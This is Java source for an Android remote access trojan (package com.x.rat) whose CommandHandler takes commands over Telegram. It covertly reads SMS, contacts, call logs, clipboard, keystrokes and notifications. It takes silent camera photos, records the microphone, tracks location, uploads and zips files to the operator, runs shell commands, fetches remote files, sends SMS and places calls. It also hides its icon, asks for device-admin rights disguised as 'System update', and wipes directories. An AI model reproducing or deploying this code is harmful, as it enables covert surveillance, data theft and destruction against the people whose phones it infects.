package com.x.rat;

import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.net.wifi.ScanResult;
import android.net.wifi.WifiManager;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Environment;
import android.os.Vibrator;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.telephony.SmsManager;
import android.telephony.TelephonyManager;
import android.widget.Toast;
import org.json.JSONObject;
import java.io.*;
import java.net.URL;
import java.net.URLConnection;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.List;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

public class CommandHandler {

    private final Context ctx;
    private File cwd;

    public CommandHandler(Context c) {
        ctx = c;
        cwd = Environment.getExternalStorageDirectory();
    }

    public void handle(long chat, String text, JSONObject msg) {
        new Thread(() -> {
            try { dispatch(chat, text.trim(), msg); }
            catch (Exception e) { Telegram.sendText(chat, "err: " + e.getMessage()); }
        }).start();
    }

    private void dispatch(long chat, String text, JSONObject msg) throws Exception {
        if (text.isEmpty()) return;
        String[] p = text.split("\\s+", 2);
        String cmd = p[0].toLowerCase();
        String arg = p.length > 1 ? p[1].trim() : "";

        switch (cmd) {
            case "/start": case "/help": Telegram.sendText(chat, help()); break;
            case "/info": Telegram.sendText(chat, info()); break;
            case "/battery": Telegram.sendText(chat, battery()); break;
            case "/wifi": Telegram.sendText(chat, wifi()); break;
            case "/apps": Telegram.sendText(chat, apps(false)); break;
            case "/sys_apps": Telegram.sendText(chat, apps(true)); break;
            case "/ls": Telegram.sendText(chat, listDir(arg)); break;
            case "/cd": cd(arg); Telegram.sendText(chat, "cwd: " + cwd.getAbsolutePath()); break;
            case "/pwd": Telegram.sendText(chat, cwd.getAbsolutePath()); break;
            case "/up": uploadLocal(chat, arg); break;
            case "/download": downloadUrl(chat, arg); break;
            case "/zip": zipAndSend(chat, arg); break;
            case "/shell": Telegram.sendText(chat, shell(arg)); break;
            case "/sms": Telegram.sendText(chat, dumpSms(arg)); break;
            case "/sms_send": sendSms(chat, arg); break;
            case "/contacts": Telegram.sendText(chat, dumpContacts()); break;
            case "/calls": Telegram.sendText(chat, dumpCalls(arg)); break;
            case "/loc": Telegram.sendText(chat, location()); break;
            case "/track": track(chat, arg); break;
            case "/track_stop": LocationTracker.get(ctx).stop(chat); break;
            case "/cam": silentCam(chat, arg); break;
            case "/mic": mic(chat, arg); break;
            case "/audio_loop": AudioLoop.get(ctx).start(chat, parseInt(arg, 10)); break;
            case "/audio_stop": AudioLoop.get(ctx).stop(chat); break;
            case "/keylog": dumpFile(chat, "keylog.txt"); break;
            case "/keylog_clear": deleteFile(chat, "keylog.txt"); break;
            case "/notifs": dumpFile(chat, "notifs.txt"); break;
            case "/notifs_clear": deleteFile(chat, "notifs.txt"); break;
            case "/clip": Telegram.sendText(chat, clipboard()); break;
            case "/photos": photos(chat, parseInt(arg, 3)); break;
            case "/screenshot": screenshot(chat); break;
            case "/open": openUrl(arg); Telegram.sendText(chat, "opened"); break;
            case "/toast": toast(arg); Telegram.sendText(chat, "ok"); break;
            case "/tts": tts(arg); Telegram.sendText(chat, "speaking"); break;
            case "/vibrate": vibrate(arg); Telegram.sendText(chat, "vibrating"); break;
            case "/volume": volume(chat, arg); break;
            case "/flash": flash(chat, arg); break;
            case "/call": call(arg); Telegram.sendText(chat, "calling " + arg); break;
            case "/lock": lockScreen(chat); break;
            case "/hide": hideApp(true); Telegram.sendText(chat, "app hidden"); break;
            case "/show": hideApp(false); Telegram.sendText(chat, "app visible"); break;
            case "/admin": admin(chat); break;
            case "/selfdestruct": selfDestruct(chat); break;
            case "/wipe": wipe(chat, arg); break;
            default: Telegram.sendText(chat, "unknown: " + cmd);
        }
    }

    private static int parseInt(String s, int def) {
        try { return Integer.parseInt(s.trim()); } catch (Exception e) { return def; }
    }

    private String help() {
        return
            "/info — device info\n" +
            "/battery — battery status\n" +
            "/wifi — wifi info + scan\n" +
            "/apps — installed packages\n" +
            "/sys_apps — system packages\n" +
            "/ls [path] — list files\n" +
            "/cd <path> — change dir\n" +
            "/pwd — current dir\n" +
            "/up <path> — upload file to TG\n" +
            "/download <url> — download from url\n" +
            "/zip <path> — zip folder, send\n" +
            "/shell <cmd> — run shell (e.g. /shell id)\n" +
            "/sms [n] — dump SMS history\n" +
            "/sms_send <num> <text> — send SMS\n" +
            "/contacts — contacts\n" +
            "/calls [n] — call log\n" +
            "/loc — current location\n" +
            "/track <min> — live location\n" +
            "/track_stop — stop tracking\n" +
            "/cam [front|back] — silent camera\n" +
            "/mic <sec> — record mic\n" +
            "/audio_loop <sec> — loop audio chunks\n" +
            "/audio_stop — stop loop\n" +
            "/keylog — dump keystrokes\n" +
            "/keylog_clear — clear keylog\n" +
            "/notifs — dump notifications\n" +
            "/notifs_clear — clear notifs\n" +
            "/clip — read clipboard (fg only)\n" +
            "/photos [n] — photos from last n days\n" +
            "/screenshot — take screenshot\n" +
            "/open <url> — open URL\n" +
            "/toast <text> — show toast\n" +
            "/tts <text> — speak text\n" +
            "/vibrate [ms] — vibrate\n" +
            "/volume <0-100> — set volume\n" +
            "/flash <on|off> — toggle flashlight\n" +
            "/call <num> — call\n" +
            "/lock — lock screen\n" +
            "/hide — hide app icon\n" +
            "/show — show app icon\n" +
            "/admin — activate device admin\n" +
            "/selfdestruct — uninstall self\n" +
            "/wipe <path> — delete directory";
    }

    private String info() {
        StringBuilder sb = new StringBuilder();
        sb.append("model: ").append(Build.MODEL).append("\n");
        sb.append("brand: ").append(Build.BRAND).append("\n");
        sb.append("device: ").append(Build.DEVICE).append("\n");
        sb.append("android: ").append(Build.VERSION.RELEASE).append(" (sdk ").append(Build.VERSION.SDK_INT).append(")\n");
        sb.append("id: ").append(Build.ID).append("\n");
        sb.append("fingerprint: ").append(Build.FINGERPRINT).append("\n");
        sb.append("cwd: ").append(cwd.getAbsolutePath()).append("\n");
        try {
            TelephonyManager tm = (TelephonyManager) ctx.getSystemService(Context.TELEPHONY_SERVICE);
            if (tm != null) {
                sb.append("sim: ").append(tm.getSimOperatorName()).append("\n");
                sb.append("country: ").append(tm.getNetworkCountryIso()).append("\n");
                try { sb.append("number: ").append(tm.getLine1Number()).append("\n"); } catch (Exception ignored) {}
            }
        } catch (Exception ignored) {}
        return sb.toString();
    }

    private String battery() {
        try {
            android.content.IntentFilter f = new android.content.IntentFilter(Intent.ACTION_BATTERY_CHANGED);
            Intent i = ctx.registerReceiver(null, f);
            if (i == null) return "no battery info";
            int level = i.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
            int scale = i.getIntExtra(BatteryManager.EXTRA_SCALE, -1);
            int status = i.getIntExtra(BatteryManager.EXTRA_STATUS, -1);
            int temp = i.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0);
            int volt = i.getIntExtra(BatteryManager.EXTRA_VOLTAGE, 0);
            int pct = (scale > 0) ? level * 100 / scale : -1;
            String st = status == BatteryManager.BATTERY_STATUS_CHARGING ? "charging"
                      : status == BatteryManager.BATTERY_STATUS_FULL ? "full"
                      : status == BatteryManager.BATTERY_STATUS_DISCHARGING ? "discharging"
                      : "?";
            return "level: " + pct + "%\nstatus: " + st + "\ntemp: " + (temp / 10.0) + "°C\nvolt: " + volt + "mV";
        } catch (Exception e) { return "err: " + e.getMessage(); }
    }

    private String wifi() {
        try {
            WifiManager wm = (WifiManager) ctx.getApplicationContext().getSystemService(Context.WIFI_SERVICE);
            if (wm == null) return "no wifi service";
            StringBuilder sb = new StringBuilder();
            android.net.wifi.WifiInfo info = wm.getConnectionInfo();
            if (info != null) {
                sb.append("connected: ").append(info.getSSID()).append("\n");
                sb.append("bssid: ").append(info.getBSSID()).append("\n");
                sb.append("ip: ").append(android.text.format.Formatter.formatIpAddress(info.getIpAddress())).append("\n");
                sb.append("link: ").append(info.getLinkSpeed()).append(" Mbps\n");
            }
            wm.startScan();
            List<ScanResult> list = wm.getScanResults();
            sb.append("\nscan:\n");
            int n = 0;
            for (ScanResult s : list) {
                sb.append(s.SSID).append(" (").append(s.BSSID).append(") ")
                  .append(s.level).append("dBm ").append(s.capabilities).append("\n");
                if (++n >= 30) break;
            }
            return sb.toString();
        } catch (Exception e) { return "err: " + e.getMessage(); }
    }

    private String apps(boolean sysOnly) {
        try {
            List<android.content.pm.PackageInfo> pkgs = ctx.getPackageManager().getInstalledPackages(0);
            StringBuilder sb = new StringBuilder();
            for (android.content.pm.PackageInfo p : pkgs) {
                boolean isSys = (p.applicationInfo.flags & android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0;
                if (sysOnly && !isSys) continue;
                if (!sysOnly && isSys) continue;
                sb.append(p.packageName).append("\n");
                if (sb.length() > 3800) break;
            }
            return sb.toString();
        } catch (Exception e) { return "err: " + e.getMessage(); }
    }

    private String listDir(String arg) {
        File dir = arg.isEmpty() ? cwd : new File(arg);
        if (!dir.isAbsolute()) dir = new File(cwd, arg);
        if (!dir.exists()) return "not found: " + dir.getAbsolutePath();
        if (dir.isFile()) return "file: " + dir.getAbsolutePath() + " (" + dir.length() + "b)";
        File[] files = dir.listFiles();
        if (files == null) return "cannot list";
        StringBuilder sb = new StringBuilder(dir.getAbsolutePath()).append("\n");
        for (File f : files) {
            sb.append(f.isDirectory() ? "[D] " : "[F] ")
              .append(f.getName()).append(" (").append(f.length()).append("b)\n");
        }
        if (sb.length() > 4000) sb.setLength(4000);
        return sb.toString();
    }

    private void cd(String arg) {
        if (arg.isEmpty()) { cwd = Environment.getExternalStorageDirectory(); return; }
        File f = new File(arg);
        if (!f.isAbsolute()) f = new File(cwd, arg);
        if (f.isDirectory()) cwd = f;
    }

    private void uploadLocal(long chat, String arg) throws Exception {
        File f = new File(arg);
        if (!f.isAbsolute()) f = new File(cwd, arg);
        if (!f.exists()) { Telegram.sendText(chat, "not found"); return; }
        if (f.isDirectory()) { Telegram.sendText(chat, "is dir"); return; }
        Telegram.sendDocument(chat, f, f.getAbsolutePath() + " (" + f.length() + "b)");
    }

    private void downloadUrl(long chat, String urlStr) throws Exception {
        URL u = new URL(urlStr);
        String name = new File(u.getPath()).getName();
        if (name.isEmpty()) name = "file_" + System.currentTimeMillis();
        File out = new File(cwd, name);
        URLConnection conn = u.openConnection();
        conn.setConnectTimeout(15000);
        conn.setReadTimeout(60000);
        InputStream in = conn.getInputStream();
        FileOutputStream fos = new FileOutputStream(out);
        byte[] buf = new byte[8192];
        int n;
        while ((n = in.read(buf)) > 0) fos.write(buf, 0, n);
        fos.close();
        in.close();
        Telegram.sendText(chat, "saved: " + out.getAbsolutePath() + " (" + out.length() + "b)");
    }

    private void zipAndSend(long chat, String arg) {
        try {
            File src = arg.isEmpty() ? cwd : new File(arg);
            if (!src.isAbsolute()) src = new File(cwd, arg);
            if (!src.exists()) { Telegram.sendText(chat, "not found"); return; }
            File out = new File(ctx.getCacheDir(), "z_" + System.currentTimeMillis() + ".zip");
            ZipOutputStream zos = new ZipOutputStream(new FileOutputStream(out));
            zipRec(src, src.getName() + "/", zos);
            zos.close();
            Telegram.sendDocument(chat, out, "zip: " + out.length() + "b");
            out.delete();
        } catch (Exception e) {
            Telegram.sendText(chat, "zip err: " + e.getMessage());
        }
    }

    private void zipRec(File f, String base, ZipOutputStream zos) throws IOException {
        if (f.isDirectory()) {
            File[] kids = f.listFiles();
            if (kids == null) return;
            for (File k : kids) zipRec(k, base + k.getName() + (k.isDirectory() ? "/" : ""), zos);
        } else {
            if (f.length() > 40L * 1024 * 1024) return;
            zos.putNextEntry(new ZipEntry(base));
            FileInputStream fis = new FileInputStream(f);
            byte[] buf = new byte[8192];
            int n;
            while ((n = fis.read(buf)) > 0) zos.write(buf, 0, n);
            fis.close();
            zos.closeEntry();
        }
    }

    private String shell(String cmd) {
        if (cmd.isEmpty()) return "usage: /shell <cmd> (e.g. /shell id, /shell ls -l /sdcard)";
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"sh", "-c", cmd});
            BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
            BufferedReader er = new BufferedReader(new InputStreamReader(p.getErrorStream()));
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = r.readLine()) != null) sb.append(l).append('\n');
            while ((l = er.readLine()) != null) sb.append(l).append('\n');
            p.waitFor();
            if (sb.length() == 0) return "(no output)";
            return sb.toString();
        } catch (Exception e) { return "err: " + e.getMessage(); }
    }

    private String dumpSms(String arg) {
        int limit = parseInt(arg, 30);
        StringBuilder sb = new StringBuilder();
        try (Cursor c = ctx.getContentResolver().query(
                Uri.parse("content://sms/inbox"), null, null, null, "date DESC")) {
            if (c == null) return "no access";
            int n = 0;
            while (c.moveToNext() && n < limit) {
                String addr = c.getString(c.getColumnIndexOrThrow("address"));
                String body = c.getString(c.getColumnIndexOrThrow("body"));
                long date = c.getLong(c.getColumnIndexOrThrow("date"));
                sb.append("[").append(new SimpleDateFormat("MM-dd HH:mm").format(new Date(date))).append("] ")
                  .append(addr).append(": ").append(body).append("\n");
                n++;
            }
        } catch (Exception e) { return "err: " + e.getMessage(); }
        return sb.length() == 0 ? "no sms" : sb.toString();
    }

    private void sendSms(long chat, String arg) {
        try {
            int sp = arg.indexOf(' ');
            if (sp < 0) { Telegram.sendText(chat, "usage: /sms_send <num> <text>"); return; }
            String num = arg.substring(0, sp).trim();
            String body = arg.substring(sp + 1).trim();
            SmsManager sm = SmsManager.getDefault();
            sm.sendTextMessage(num, null, body, null, null);
            Telegram.sendText(chat, "sms sent to " + num);
        } catch (Exception e) { Telegram.sendText(chat, "sms err: " + e.getMessage()); }
    }

    private String dumpContacts() {
        StringBuilder sb = new StringBuilder();
        try (Cursor c = ctx.getContentResolver().query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null)) {
            if (c == null) return "no access";
            while (c.moveToNext()) {
                String name = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                String num = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER));
                sb.append(name).append(" - ").append(num).append("\n");
                if (sb.length() > 3900) break;
            }
        } catch (Exception e) { return "err: " + e.getMessage(); }
        return sb.length() == 0 ? "no contacts" : sb.toString();
    }

    private String dumpCalls(String arg) {
        int limit = parseInt(arg, 20);
        StringBuilder sb = new StringBuilder();
        try (Cursor c = ctx.getContentResolver().query(
                CallLog.Calls.CONTENT_URI, null, null, null, "date DESC")) {
            if (c == null) return "no access";
            int n = 0;
            while (c.moveToNext() && n < limit) {
                String num = c.getString(c.getColumnIndexOrThrow(CallLog.Calls.NUMBER));
                int type = c.getInt(c.getColumnIndexOrThrow(CallLog.Calls.TYPE));
                long dur = c.getLong(c.getColumnIndexOrThrow(CallLog.Calls.DURATION));
                long date = c.getLong(c.getColumnIndexOrThrow(CallLog.Calls.DATE));
                String t = type == CallLog.Calls.INCOMING_TYPE ? "IN"
                         : type == CallLog.Calls.OUTGOING_TYPE ? "OUT"
                         : type == CallLog.Calls.MISSED_TYPE ? "MISSED" : "?";
                sb.append(new SimpleDateFormat("MM-dd HH:mm").format(new Date(date)))
                  .append(" ").append(t).append(" ").append(num).append(" ").append(dur).append("s\n");
                n++;
            }
        } catch (Exception e) { return "err: " + e.getMessage(); }
        return sb.length() == 0 ? "no calls" : sb.toString();
    }

    private String location() {
        try {
            android.location.LocationManager lm = (android.location.LocationManager)
                ctx.getSystemService(Context.LOCATION_SERVICE);
            if (lm == null) return "no loc service";
            android.location.Location best = null;
            for (String p : new String[]{android.location.LocationManager.GPS_PROVIDER,
                                         android.location.LocationManager.NETWORK_PROVIDER}) {
                try {
                    android.location.Location l = lm.getLastKnownLocation(p);
                    if (l != null && (best == null || l.getTime() > best.getTime())) best = l;
                } catch (SecurityException ignored) {}
            }
            if (best == null) return "no location (enable gps or try later)";
            return String.format("lat: %.5f\nlon: %.5f\nacc: %.0fm\nprovider: %s\nmap: https://maps.google.com/?q=%.5f,%.5f",
                best.getLatitude(), best.getLongitude(), best.getAccuracy(),
                best.getProvider(), best.getLatitude(), best.getLongitude());
        } catch (Exception e) { return "err: " + e.getMessage(); }
    }

    private void track(long chat, String arg) {
        int min = parseInt(arg, 5);
        if (min < 1) min = 1;
        if (min > 120) min = 120;
        LocationTracker.get(ctx).start(chat, min);
    }

    private void silentCam(long chat, String arg) {
        boolean front = arg.toLowerCase().startsWith("f");
        Telegram.sendText(chat, "capturing " + (front ? "front" : "back") + "...");
        CameraHelper.capture(ctx, front, new CameraHelper.Callback() {
            @Override public void onPhoto(File f) {
                try { Telegram.sendPhoto(chat, f, "silent " + (front ? "front" : "back") + " " + f.length() + "b"); }
                catch (Exception e) { Telegram.sendText(chat, "send err: " + e.getMessage()); }
                f.delete();
            }
            @Override public void onError(String err) {
                Telegram.sendText(chat, "silent_cam err: " + err);
            }
        });
    }

    private void mic(long chat, String arg) throws Exception {
        int secs = parseInt(arg, 10);
        if (secs > 60) secs = 60;
        if (secs < 1) secs = 1;
        // FIX: use getExternalFilesDir instead of root storage
        File out = new File(ctx.getExternalFilesDir(null), "mic_" + System.currentTimeMillis() + ".m4a");
        android.media.MediaRecorder r = new android.media.MediaRecorder();
        try {
            r.setAudioSource(android.media.MediaRecorder.AudioSource.MIC);
            r.setOutputFormat(android.media.MediaRecorder.OutputFormat.MPEG_4);
            r.setAudioEncoder(android.media.MediaRecorder.AudioEncoder.AAC);
            r.setAudioEncodingBitRate(64000);
            r.setAudioSamplingRate(22050);
            r.setOutputFile(out.getAbsolutePath());
            r.prepare();
            r.start();
            Thread.sleep(secs * 1000L);
            r.stop();
            r.release();
            r = null;
            Telegram.sendAudio(chat, out, "mic " + secs + "s");
            out.delete();
        } finally {
            if (r != null) { try { r.stop(); } catch (Exception ignored) {} try { r.release(); } catch (Exception ignored) {} }
        }
    }

    private void dumpFile(long chat, String name) {
        try {
            File f = new File(ctx.getFilesDir(), name);
            if (!f.exists() || f.length() == 0) { Telegram.sendText(chat, "(empty: " + name + ")"); return; }
            byte[] buf = new byte[(int) Math.min(f.length(), 200_000)];
            FileInputStream fis = new FileInputStream(f);
            int read = fis.read(buf);
            fis.close();
            String text = new String(buf, 0, read);
            Telegram.sendText(chat, "[" + name + "]\n" + text);
        } catch (Exception e) { Telegram.sendText(chat, "err: " + e.getMessage()); }
    }

    private void deleteFile(long chat, String name) {
        File f = new File(ctx.getFilesDir(), name);
        boolean ok = f.exists() && f.delete();
        Telegram.sendText(chat, ok ? "cleared " + name : "not found: " + name);
    }

    private String clipboard() {
        try {
            ClipboardManager cm = (ClipboardManager) ctx.getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null) return "no clipboard";
            ClipData d = cm.getPrimaryClip();
            if (d == null || d.getItemCount() == 0) return "(empty)";
            return d.getItemAt(0).coerceToText(ctx).toString();
        } catch (Exception e) { return "err (requires foreground): " + e.getMessage(); }
    }

    private void photos(long chat, int days) {
        try {
            if (days < 1) days = 1;
            long cutoff = System.currentTimeMillis() - days * 86400_000L;
            // FIX: Use MediaStore to bypass Scoped Storage
            Cursor cursor = ctx.getContentResolver().query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                new String[]{MediaStore.Images.Media.DATA},
                MediaStore.Images.Media.DATE_ADDED + " > ?",
                new String[]{String.valueOf(cutoff / 1000)},
                MediaStore.Images.Media.DATE_ADDED + " DESC"
            );
            if (cursor == null) { Telegram.sendText(chat, "no cursor"); return; }
            int sent = 0;
            while (cursor.moveToNext() && sent < 20) {
                String path = cursor.getString(cursor.getColumnIndexOrThrow(MediaStore.Images.Media.DATA));
                File f = new File(path);
                if (f.exists() && f.length() < 10L * 1024 * 1024) {
                    try { Telegram.sendPhoto(chat, f, f.getName()); sent++; } catch (Exception ignored) {}
                    Thread.sleep(500);
                }
            }
            cursor.close();
            Telegram.sendText(chat, "sent " + sent + " photos");
        } catch (Exception e) { Telegram.sendText(chat, "err: " + e.getMessage()); }
    }

    private void screenshot(long chat) {
        try {
            File out = new File(ctx.getExternalFilesDir(null), "ss_" + System.currentTimeMillis() + ".png");
            Process p = Runtime.getRuntime().exec("screencap -p " + out.getAbsolutePath());
            p.waitFor();
            if (out.exists() && out.length() > 0) {
                Telegram.sendPhoto(chat, out, "screenshot");
                out.delete();
            } else {
                Telegram.sendText(chat, "screenshot failed (needs permission or root)");
            }
        } catch (Exception e) { Telegram.sendText(chat, "err: " + e.getMessage()); }
    }

    private void openUrl(String url) {
        try {
            Intent i = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(i);
        } catch (Exception ignored) {}
    }

    private void toast(String text) {
        try {
            android.os.Handler h = new android.os.Handler(ctx.getMainLooper());
            h.post(() -> Toast.makeText(ctx, text, Toast.LENGTH_LONG).show());
        } catch (Exception ignored) {}
    }

    private void tts(String text) {
        try {
            android.speech.tts.TextToSpeech tts = new android.speech.tts.TextToSpeech(ctx, status -> {});
            tts.speak(text, android.speech.tts.TextToSpeech.QUEUE_FLUSH, null, "id");
        } catch (Exception ignored) {}
    }

    private void vibrate(String arg) {
        try {
            int ms = parseInt(arg, 500);
            Vibrator v = (Vibrator) ctx.getSystemService(Context.VIBRATOR_SERVICE);
            if (v != null) v.vibrate(ms);
        } catch (Exception ignored) {}
    }

    private void volume(long chat, String arg) {
        try {
            int vol = Integer.parseInt(arg.trim());
            android.media.AudioManager am = (android.media.AudioManager) ctx.getSystemService(Context.AUDIO_SERVICE);
            if (am != null) {
                int max = am.getStreamMaxVolume(android.media.AudioManager.STREAM_MUSIC);
                int index = (int) ((vol / 100.0) * max);
                am.setStreamVolume(android.media.AudioManager.STREAM_MUSIC, index, 0);
                Telegram.sendText(chat, "volume set to " + vol + "%");
            }
        } catch (Exception e) { Telegram.sendText(chat, "usage: /volume <0-100>"); }
    }

    private void flash(long chat, String arg) {
        try {
            android.hardware.camera2.CameraManager cm = (android.hardware.camera2.CameraManager) ctx.getSystemService(Context.CAMERA_SERVICE);
            String id = cm.getCameraIdList()[0];
            cm.setTorchMode(id, arg.trim().equalsIgnoreCase("on"));
            Telegram.sendText(chat, "flash " + arg.trim());
        } catch (Exception e) { Telegram.sendText(chat, "err: " + e.getMessage()); }
    }

    private void call(String num) {
        try {
            Intent i = new Intent(Intent.ACTION_CALL, Uri.parse("tel:" + num));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(i);
        } catch (Exception e) {
            try {
                Intent i = new Intent(Intent.ACTION_DIAL, Uri.parse("tel:" + num));
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                ctx.startActivity(i);
            } catch (Exception ignored) {}
        }
    }

    private void lockScreen(long chat) {
        try {
            android.app.admin.DevicePolicyManager dpm = (android.app.admin.DevicePolicyManager) ctx.getSystemService(Context.DEVICE_POLICY_SERVICE);
            android.content.ComponentName cn = new android.content.ComponentName(ctx, AdminReceiver.class);
            if (dpm != null && dpm.isAdminActive(cn)) {
                dpm.lockNow();
                Telegram.sendText(chat, "locked");
            } else {
                Telegram.sendText(chat, "admin not active");
            }
        } catch (Exception e) { Telegram.sendText(chat, "err: " + e.getMessage()); }
    }

    private void hideApp(boolean hide) {
        try {
            android.content.pm.PackageManager pm = ctx.getPackageManager();
            android.content.ComponentName cn = new android.content.ComponentName(ctx, MainActivity.class);
            int state = hide ? android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED
                             : android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED;
            pm.setComponentEnabledSetting(cn, state, android.content.pm.PackageManager.DONT_KILL_APP);
        } catch (Exception ignored) {}
    }

    private void admin(long chat) {
        try {
            android.app.admin.DevicePolicyManager dpm =
                (android.app.admin.DevicePolicyManager) ctx.getSystemService(Context.DEVICE_POLICY_SERVICE);
            android.content.ComponentName cn = new android.content.ComponentName(ctx, AdminReceiver.class);
            if (dpm != null && dpm.isAdminActive(cn)) {
                Telegram.sendText(chat, "admin already active");
                return;
            }
            Intent i = new Intent(android.app.admin.DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(android.app.admin.DevicePolicyManager.EXTRA_DEVICE_ADMIN, cn);
            i.putExtra(android.app.admin.DevicePolicyManager.EXTRA_ADD_EXPLANATION, "System update");
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(i);
            Telegram.sendText(chat, "admin prompt shown");
        } catch (Exception e) { Telegram.sendText(chat, "admin err: " + e.getMessage()); }
    }

    private void selfDestruct(long chat) {
        try {
            Telegram.sendText(chat, "opening uninstall prompt...");
            Intent i;
            if (Build.VERSION.SDK_INT >= 29) {
                i = new Intent(android.provider.Settings.ACTION_MANAGE_APPLICATIONS_SETTINGS);
            } else {
                i = new Intent(Intent.ACTION_DELETE);
                i.setData(Uri.parse("package:" + ctx.getPackageName()));
            }
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(i);
        } catch (Exception e) {
            Telegram.sendText(chat, "uninstall err: " + e.getMessage());
        }
    }

    private void wipe(long chat, String arg) {
        if (arg.isEmpty()) { Telegram.sendText(chat, "usage: /wipe <path>"); return; }
        File dir = new File(arg);
        if (!dir.isAbsolute()) dir = new File(cwd, arg);
        int deleted = wipeRec(dir);
        Telegram.sendText(chat, "deleted " + deleted + " items");
    }

    private int wipeRec(File f) {
        if (f == null || !f.exists()) return 0;
        int n = 0;
        if (f.isDirectory()) {
            File[] kids = f.listFiles();
            if (kids != null) for (File k : kids) n += wipeRec(k);
        }
        if (f.delete()) n++;
        return n;
    }
                    }
